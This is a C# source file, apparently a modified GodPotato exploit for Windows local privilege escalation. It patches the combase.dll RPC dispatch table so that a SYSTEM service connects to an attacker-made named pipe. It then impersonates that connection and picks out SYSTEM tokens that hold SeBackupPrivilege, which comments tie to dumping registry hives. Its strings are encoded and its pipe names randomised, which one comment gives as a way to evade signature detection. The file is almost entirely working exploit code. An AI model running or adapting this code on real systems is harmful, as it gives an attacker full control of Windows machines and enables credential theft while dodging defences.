using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Permissions;
using System.Security.Principal;
using System.Threading;
using TokenLib;
using static NativeInterop.NativeMethods;
using static NativeInterop.NewOrcbRPC;

namespace NativeInterop
{
    public class ExtContext
    {
        private static readonly Guid orcbRPCGuid = new Guid("18f70770-8e64-11cf-9af1-0020af6e72f4");
        public IntPtr CombaseModule { get; private set; }
        public IntPtr DispatchTablePtr { get; private set; }
        public IntPtr UseProtseqFunctionPtr { get; private set; } = IntPtr.Zero;
        public uint UseProtseqFunctionParamCount { get; private set; } = 0xffffff;

        private NewOrcbRPC newOrcbRPC;
        private IntPtr[] dispatchTable = null;
        private short[] fmtStringOffsetTable = null;
        private IntPtr procString = IntPtr.Zero;
        private Delegate useProtseqDelegate;
        private WindowsIdentity systemIdentity;
        private Thread pipeServerThread;
        public TextWriter ConsoleWriter { get; private set; }
        public string PipeName { get; set; }
        public bool IsStart { get; private set; }
        public bool IsHook { get; private set; }
        public string CombaseDiagnostics { get; private set; } = null;

        // Pipe names are derived from the caller-supplied PipeName (a random GUID
        // in Program.Main) instead of a hardcoded, signature-friendly constant.
        public string serverPipe { get; private set; }
        public string clientPipe { get; private set; }

        public ExtContext(TextWriter consoleWriter, string pipeName)
        {
            this.PipeName = pipeName;
            this.serverPipe = $@"\\.\pipe\{pipeName}\pipe\epmapper";
            this.clientPipe = TokenLib.DS.Decode("NDk7OTQFNCpgNjU5OzYyNSkudSozKj91") + pipeName + TokenLib.DS.Decode("AQYqMyo/Bj8qNzsqKj8oBw==");
            this.newOrcbRPC = new NewOrcbRPC(this);
            this.ConsoleWriter = consoleWriter;

            InitContext();

            if (CombaseModule == IntPtr.Zero)
            {
                throw new Exception("No combase module found");
            }
            else if (dispatchTable == null || procString == IntPtr.Zero || UseProtseqFunctionPtr == IntPtr.Zero)
            {
                throw new Exception("Cannot find IDL structure. " + (CombaseDiagnostics ?? string.Empty));
            }


            // Code obfuscation support
            else if (UseProtseqFunctionParamCount == 4)
            {
                delegateFun4 df4 = newOrcbRPC.fun4;
                useProtseqDelegate = df4;
            }
            else if (UseProtseqFunctionParamCount == 5)
            {
                delegateFun5 df5 = newOrcbRPC.fun5;
                useProtseqDelegate = df5;
            }
            else if (UseProtseqFunctionParamCount == 6)
            {
                delegateFun6 df6 = newOrcbRPC.fun6;
                useProtseqDelegate = df6;
            }
            else if (UseProtseqFunctionParamCount == 7)
            {
                delegateFun7 df7 = newOrcbRPC.fun7;
                useProtseqDelegate = df7;
            }
            else if (UseProtseqFunctionParamCount == 8)
            {
                delegateFun8 df8 = newOrcbRPC.fun8;
                useProtseqDelegate = df8;
            }
            else if (UseProtseqFunctionParamCount == 9)
            {
                delegateFun9 df9 = newOrcbRPC.fun9;
                useProtseqDelegate = df9;
            }
            else if (UseProtseqFunctionParamCount == 10)
            {
                delegateFun10 df10 = newOrcbRPC.fun10;
                useProtseqDelegate = df10;
            }
            else if (UseProtseqFunctionParamCount == 11)
            {
                delegateFun11 df11 = newOrcbRPC.fun11;
                useProtseqDelegate = df11;
            }
            else if (UseProtseqFunctionParamCount == 12)
            {
                delegateFun12 df12 = newOrcbRPC.fun12;
                useProtseqDelegate = df12;
            }
            else if (UseProtseqFunctionParamCount == 13)
            {
                delegateFun13 df13 = newOrcbRPC.fun13;
                useProtseqDelegate = df13;
            }
            else if (UseProtseqFunctionParamCount == 14)
            {
                delegateFun14 df14 = newOrcbRPC.fun14;
                useProtseqDelegate = df14;
            }
            else {
                throw new Exception($"UseProtseqFunctionParamCount == ${UseProtseqFunctionParamCount}");
            
            }
        }

        private static bool IsInModule(IntPtr ptr, long moduleBase, int moduleSize)
        {
            if (ptr == IntPtr.Zero)
            {
                return false;
            }
            long value = ptr.ToInt64();
            return value >= moduleBase && value < moduleBase + moduleSize;
        }

        protected void InitContext()
        {
            ProcessModuleCollection processModules = Process.GetCurrentProcess().Modules;
            foreach (ProcessModule processModule in processModules)
            {
                if (processModule.ModuleName == null || processModule.ModuleName.ToLower() != TokenLib.DS.Decode("OTU3ODspP3Q+NjY="))
                {
                    continue;
                }

                CombaseModule = processModule.BaseAddress;
                long moduleBase = processModule.BaseAddress.ToInt64();
                int moduleSize = processModule.ModuleMemorySize;

                byte[] dllContent = new byte[moduleSize];
                Marshal.Copy(processModule.BaseAddress, dllContent, 0, dllContent.Length);

                int structSize = Marshal.SizeOf(typeof(RPC_SERVER_INTERFACE));
                byte[] guidBytes = orcbRPCGuid.ToByteArray();

                // Pattern 1: [Length][GUID] -- original GodPotato adjacency layout.
                MemoryStream patternStream = new MemoryStream();
                BinaryWriter binaryWriter = new BinaryWriter(patternStream);
                binaryWriter.Write(structSize);
                binaryWriter.Write(guidBytes);
                binaryWriter.Flush();

                List<int> candidates = Sunday.Search(dllContent, patternStream.ToArray());
                int structOffsetDelta = 0;

                // Windows 11 fallback: newer combase.dll builds may no longer place
                // the Length field adjacent to the interface GUID. Retry GUID-only
                // and let structural validation locate the real RPC_SERVER_INTERFACE.
                if (candidates.Count == 0)
                {
                    candidates = Sunday.Search(dllContent, guidBytes);
                    structOffsetDelta = 4;
                }

                foreach (int rawMatch in candidates)
                {
                    long match = rawMatch - structOffsetDelta;
                    if (match < 0 || match + structSize > moduleSize)
                    {
                        continue;
                    }

                    RPC_SERVER_INTERFACE rpcServerInterface;
                    try
                    {
                        rpcServerInterface = (RPC_SERVER_INTERFACE)Marshal.PtrToStructure(new IntPtr(moduleBase + match), typeof(RPC_SERVER_INTERFACE));
                    }
                    catch
                    {
                        continue;
                    }

                    // Structural validation -- rejects false positives found on Win11.
                    if (rpcServerInterface.Length != (uint)structSize) continue;
                    if (rpcServerInterface.InterfaceId.SyntaxGUID != orcbRPCGuid) continue;
                    if (!IsInModule(rpcServerInterface.DispatchTable, moduleBase, moduleSize)) continue;
                    if (!IsInModule(rpcServerInterface.InterpreterInfo, moduleBase, moduleSize)) continue;

                    RPC_DISPATCH_TABLE rpcDispatchTable;
                    try
                    {
                        rpcDispatchTable = (RPC_DISPATCH_TABLE)Marshal.PtrToStructure(rpcServerInterface.DispatchTable, typeof(RPC_DISPATCH_TABLE));
                    }
                    catch
                    {
                        continue;
                    }
                    if (rpcDispatchTable.DispatchTableCount < 1 || rpcDispatchTable.DispatchTableCount > 64) continue;
                    if (!IsInModule(rpcDispatchTable.DispatchTable, moduleBase, moduleSize)) continue;

                    MIDL_SERVER_INFO midlServerInfo;
                    try
                    {
                        midlServerInfo = (MIDL_SERVER_INFO)Marshal.PtrToStructure(rpcServerInterface.InterpreterInfo, typeof(MIDL_SERVER_INFO));
                    }
                    catch
                    {
                        continue;
                    }
                    if (!IsInModule(midlServerInfo.DispatchTable, moduleBase, moduleSize)) continue;
                    if (!IsInModule(midlServerInfo.ProcString, moduleBase, moduleSize)) continue;
                    if (!IsInModule(midlServerInfo.FmtStringOffset, moduleBase, moduleSize)) continue;

                    DispatchTablePtr = midlServerInfo.DispatchTable;
                    IntPtr fmtStringOffsetTablePtr = midlServerInfo.FmtStringOffset;
                    procString = midlServerInfo.ProcString;
                    dispatchTable = new IntPtr[rpcDispatchTable.DispatchTableCount];
                    fmtStringOffsetTable = new short[rpcDispatchTable.DispatchTableCount];

                    for (int i = 0; i < dispatchTable.Length; i++)
                    {
                        dispatchTable[i] = Marshal.ReadIntPtr(DispatchTablePtr, i * IntPtr.Size);
                    }

                    for (int i = 0; i < fmtStringOffsetTable.Length; i++)
                    {
                        fmtStringOffsetTable[i] = Marshal.ReadInt16(fmtStringOffsetTablePtr, i * Marshal.SizeOf(typeof(short)));
                    }
                    UseProtseqFunctionPtr = dispatchTable[0];
                    UseProtseqFunctionParamCount = Marshal.ReadByte(procString, fmtStringOffsetTable[0] + 19);

                    if (!IsInModule(UseProtseqFunctionPtr, moduleBase, moduleSize)) continue;
                    if (UseProtseqFunctionParamCount < 4 || UseProtseqFunctionParamCount > 14) continue;

                    return;
                }

                // No candidate validated -- reset to constructor failure defaults
                // and keep diagnostics for the error message.
                DispatchTablePtr = IntPtr.Zero;
                procString = IntPtr.Zero;
                UseProtseqFunctionPtr = IntPtr.Zero;
                UseProtseqFunctionParamCount = 0xffffff;
                dispatchTable = null;
                fmtStringOffsetTable = null;
                CombaseDiagnostics = $"combase.dll scanned (size={moduleSize}), pattern hits={candidates.Count}, none structurally validated.";
            }
        }

        protected void PipeServer()
        {
            IntPtr pipeServerHandle = NativeMethods.BAD_HANLE;

            IntPtr securityDescriptor;
            uint securityDescriptorSize;

            ConvertStringSecurityDescriptorToSecurityDescriptor("D:(A;OICI;GA;;;WD)", 1, out securityDescriptor, out securityDescriptorSize);

            try
            {

                NativeMethods.SECURITY_ATTRIBUTES securityAttributes = new NativeMethods.SECURITY_ATTRIBUTES();
                securityAttributes.pSecurityDescriptor = securityDescriptor;
                securityAttributes.nLength = Marshal.SizeOf(typeof(NativeMethods.SECURITY_ATTRIBUTES));
                pipeServerHandle = CreateNamedPipe(serverPipe, NativeMethods.PIPE_ACCESS_DUPLEX, NativeMethods.PIPE_TYPE_BYTE | NativeMethods.PIPE_READMODE_BYTE | NativeMethods.PIPE_WAIT, NativeMethods.PIPE_UNLIMITED_INSTANCES, 521, 0, 123, ref securityAttributes);

                
                ConsoleWriter.WriteLine("[+] Created Pipe Name: " + serverPipe);
                if (pipeServerHandle != BAD_HANLE)
                {
                    bool isConnect = ConnectNamedPipe(pipeServerHandle, IntPtr.Zero);

                    if ((isConnect || Marshal.GetLastWin32Error() == ERROR_PIPE_CONNECTED) && IsStart)
                    {
                        
                        ConsoleWriter.WriteLine("[+] Pipe Connected!");
                        if (ImpersonateNamedPipeClient(pipeServerHandle))
                        {
                            systemIdentity = WindowsIdentity.GetCurrent();
                            if (systemIdentity.ImpersonationLevel <= TokenImpersonationLevel.Identification)
                            {
                                RevertToSelf();
                            }

                            
                            ConsoleWriter.WriteLine("[+] Impersonated Client: " + systemIdentity.Name);
                            ConsoleWriter.WriteLine("[+] Searching for System Token...");

                            bool isFindSystemToken = false;
                            bool isFindPrivilegedToken = false;
                            int systemTokensSeen = 0;
                            string systemSid = TokenLib.DS.Decode("CXdrd293a2I=");

                            if (systemIdentity.ImpersonationLevel >= TokenImpersonationLevel.Impersonation)
                            {
                                // Pass 1: prefer SYSTEM tokens that actually hold SeBackupPrivilege.
                                // Service-hardened SYSTEM tokens (stripped svchost tokens) run as SYSTEM
                                // but lack SeBackupPrivilege, making 'reg save' fail with
                                // ERROR_PRIVILEGE_NOT_HELD even under a SYSTEM primary token.
                                TokenLib.TokenUtils.ListProcessTokens(-1, processToken => {
                                    if (processToken.SID == systemSid && processToken.ImpersonationLevel >= TokenImpersonationLevel.Impersonation && processToken.IntegrityLevel >= TokenLib.IntegrityLevel.SystemIntegrity)
                                    {
                                        systemTokensSeen++;
                                        if (TokenLib.TokenUtils.tokenHasPriv(processToken.TokenHandle, "SeBackupPrivilege"))
                                        {
                                            systemIdentity = new WindowsIdentity(processToken.TokenHandle);

                                            ConsoleWriter.WriteLine("[+] PID: {0} | Token: 0x{1:x} | User: {2}", processToken.TargetProcessId, processToken.TargetProcessToken, processToken.UserName);
                                            isFindSystemToken = true;
                                            isFindPrivilegedToken = true;
                                            processToken.Close();
                                            return false;
                                        }
                                    }
                                    processToken.Close();
                                    return true;
                                });

                                // Pass 2 (fallback): accept any impersonatable SYSTEM token when no
                                // privilege-bearing one is present in the handle table. Token handles
                                // are transient (processes open them on demand), so availability is
                                // timing-dependent -- a retry often surfaces different tokens.
                                if (!isFindSystemToken && systemTokensSeen > 0)
                                {
                                    TokenLib.TokenUtils.ListProcessTokens(-1, processToken => {
                                        if (processToken.SID == systemSid && processToken.ImpersonationLevel >= TokenImpersonationLevel.Impersonation && processToken.IntegrityLevel >= TokenLib.IntegrityLevel.SystemIntegrity)
                                        {
                                            systemIdentity = new WindowsIdentity(processToken.TokenHandle);

                                            ConsoleWriter.WriteLine("[+] PID: {0} | Token: 0x{1:x} | User: {2}", processToken.TargetProcessId, processToken.TargetProcessToken, processToken.UserName);
                                            isFindSystemToken = true;
                                            processToken.Close();
                                            return false;
                                        }
                                        processToken.Close();
                                        return true;
                                    });
                                }
                            }

                            ConsoleWriter.WriteLine("[+] Found System Token: " + isFindSystemToken);
                            if (isFindSystemToken && isFindPrivilegedToken)
                            {
                                ConsoleWriter.WriteLine("[+] Selected SYSTEM token holds SeBackupPrivilege.");
                            }
                            else if (isFindSystemToken)
                            {
                                ConsoleWriter.WriteLine("[!] {0} SYSTEM token(s) seen, none held SeBackupPrivilege; using best available (backup ops may fail).", systemTokensSeen);
                            }
                            else
                            {
                                ConsoleWriter.WriteLine("[!] No impersonatable SYSTEM token in handle table this run; retrying may find one.");
                            }
                            RevertToSelf();
                        }
                        else
                        {
                            ConsoleWriter.WriteLine($"[-] 'ImpersonateNamedPipeClient' failed. Win32Error: '{Marshal.GetLastWin32Error()}'");
                        }
                    }
                    else
                    {
                        ConsoleWriter.WriteLine("[-] ConnectNamedPipe timeout.");
                    }
                }
                else
                {
                    ConsoleWriter.WriteLine($"[-] CreateNamedPipe fail. Win32Error: '{Marshal.GetLastWin32Error()}'");
                }
            }
            catch (Exception e)
            {
                ConsoleWriter.WriteLine($"[-] Error! Exception: {e.Message}");
            }

            if (pipeServerHandle != BAD_HANLE)
            {
                CloseHandle(pipeServerHandle);
            }

            return;
        }

        public void Start() {
            if (IsHook && !IsStart)
            {
                pipeServerThread = new Thread(PipeServer);
                pipeServerThread.IsBackground = true;
                pipeServerThread.Start();
                IsStart = true;
            }
            else
            {
                throw new Exception("IsHook == false");
            }
        
        }

        public void HookRPC()
        {
            uint old;
            VirtualProtect(DispatchTablePtr, (uint)(IntPtr.Size * dispatchTable.Length), 0x04, out old);
            Marshal.WriteIntPtr(DispatchTablePtr, Marshal.GetFunctionPointerForDelegate(useProtseqDelegate));
            IsHook = true;
        }
        public void Restore()
        {
            if (IsHook && UseProtseqFunctionPtr != IntPtr.Zero)
            {
                Marshal.WriteIntPtr(DispatchTablePtr, UseProtseqFunctionPtr);
            }
            else
            {
                throw new Exception("IsHook == false");
            }
        }
        public void Stop()
        {
            if (IsStart)
            {
                IsStart = false;
                if (pipeServerThread.IsAlive)
                {
                    try
                    {
                        TokenLib.SECURITY_ATTRIBUTES securityAttributes = new TokenLib.SECURITY_ATTRIBUTES();
                        IntPtr pipeClientHandle = NativeMethod.CreateFileW(serverPipe, (int)(NativeMethod.GENERIC_READ | NativeMethod.GENERIC_WRITE), FileShare.ReadWrite, ref securityAttributes, FileMode.Open, 0, IntPtr.Zero);
                        FileStream stream = new FileStream(pipeClientHandle, FileAccess.ReadWrite);
                        stream.WriteByte(0xaa);
                        stream.Flush();
                        stream.Close();
                    }
                    catch
                    {
                        pipeServerThread.Interrupt();
                        pipeServerThread.Abort();
                    }
                }
            }
            else
            {
                throw new Exception("IsStart == false");
            }
        }

        public WindowsIdentity GetToken() {
            return systemIdentity;
        }

    }

    class NewOrcbRPC
    {
        private ExtContext ExtContext;
        public NewOrcbRPC(ExtContext ExtContext)
        {
            this.ExtContext = ExtContext;
        }
        public int fun(IntPtr ppdsaNewBindings, IntPtr ppdsaNewSecurity)
        {
            string[] endpoints = { ExtContext.clientPipe, "ncacn_ip_tcp:255.255.255.255" };

            int entrieSize = 3;
            for (int i = 0; i < endpoints.Length; i++)
            {
                entrieSize += endpoints[i].Length;
                entrieSize++;
            }

            int memroySize = entrieSize * 2 + 10;

            IntPtr pdsaNewBindings = Marshal.AllocHGlobal(memroySize);

            for (int i = 0; i < memroySize; i++)
            {
                Marshal.WriteByte(pdsaNewBindings, i, 0x00);
            }

            int offset = 0;

            Marshal.WriteInt16(pdsaNewBindings, offset, (short)entrieSize);
            offset += 2;
            Marshal.WriteInt16(pdsaNewBindings, offset, (short)(entrieSize - 2));
            offset += 2;

            for (int i = 0; i < endpoints.Length; i++)
            {
                string endpoint = endpoints[i];
                for (int j = 0; j < endpoint.Length; j++)
                {
                    Marshal.WriteInt16(pdsaNewBindings, offset, (short)endpoint[j]);
                    offset += 2;
                }
                offset += 2;
            }
            Marshal.WriteIntPtr(ppdsaNewBindings, pdsaNewBindings);
            
            return 0;
        }
        public delegate int delegateFun4(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3);
        public delegate int delegateFun5(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4);
        public delegate int delegateFun6(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5);
        public delegate int delegateFun7(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6);
        public delegate int delegateFun8(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7);
        public delegate int delegateFun9(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8);
        public delegate int delegateFun10(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9);
        public delegate int delegateFun11(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10);
        public delegate int delegateFun12(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11);
        public delegate int delegateFun13(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11, IntPtr p12);
        public delegate int delegateFun14(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11, IntPtr p12, IntPtr p13);
        public  int fun4(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3)
        {
            return fun(p2, p3);
        }
        public  int fun5(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4)
        {
            return fun(p3, p4);
        }
        public  int fun6(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5)
        {
            return fun(p4, p5);
        }
        public  int fun7(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6)
        {
            return fun(p5, p6);
        }
        public  int fun8(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7)
        {
            return fun(p6, p7);
        }
        public  int fun9(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8)
        {
            return fun(p7, p8);
        }
        public  int fun10(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9)
        {
            return fun(p8, p9);
        }
        public  int fun11(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10)
        {
            return fun(p9, p10);
        }
        public  int fun12(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11)
        {
            return fun(p10, p11);
        }
        public  int fun13(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11, IntPtr p12)
        {
            return fun(p11, p12);
        }
        public  int fun14(IntPtr p0, IntPtr p1, IntPtr p2, IntPtr p3, IntPtr p4, IntPtr p5, IntPtr p6, IntPtr p7, IntPtr p8, IntPtr p9, IntPtr p10, IntPtr p11, IntPtr p12, IntPtr p13)
        {
            return fun(p12, p13);
        }


    }
    class Sunday
    {
        private static int ALPHA_BET = 512;

        private static int[] ComputeOccurence(byte[] pattern)
        {
            int[] table = new int[ALPHA_BET];
            for (char a = (char)0; a < (char)ALPHA_BET; a++)
            {
                table[a] = -1;
            }

            for (int i = 0; i < pattern.Length; i++)
            {
                byte a = pattern[i];
                table[a] = i;
            }
            return table;
        }

        public static List<int> Search(byte[] text, byte[] pattern)
        {
            List<int> matchs = new List<int>();

            int i = 0;
            int[] table = ComputeOccurence(pattern);
            while (i <= text.Length - pattern.Length)
            {
                int j = 0;
                while (j < pattern.Length && text[i + j] == pattern[j])
                {
                    j++;
                }
                if (j == pattern.Length)
                {
                    matchs.Add(i);
                }
                i += pattern.Length;
                if (i < text.Length)
                {
                    i -= table[text[i]];
                }
            }
            return matchs;
        }
    }

}
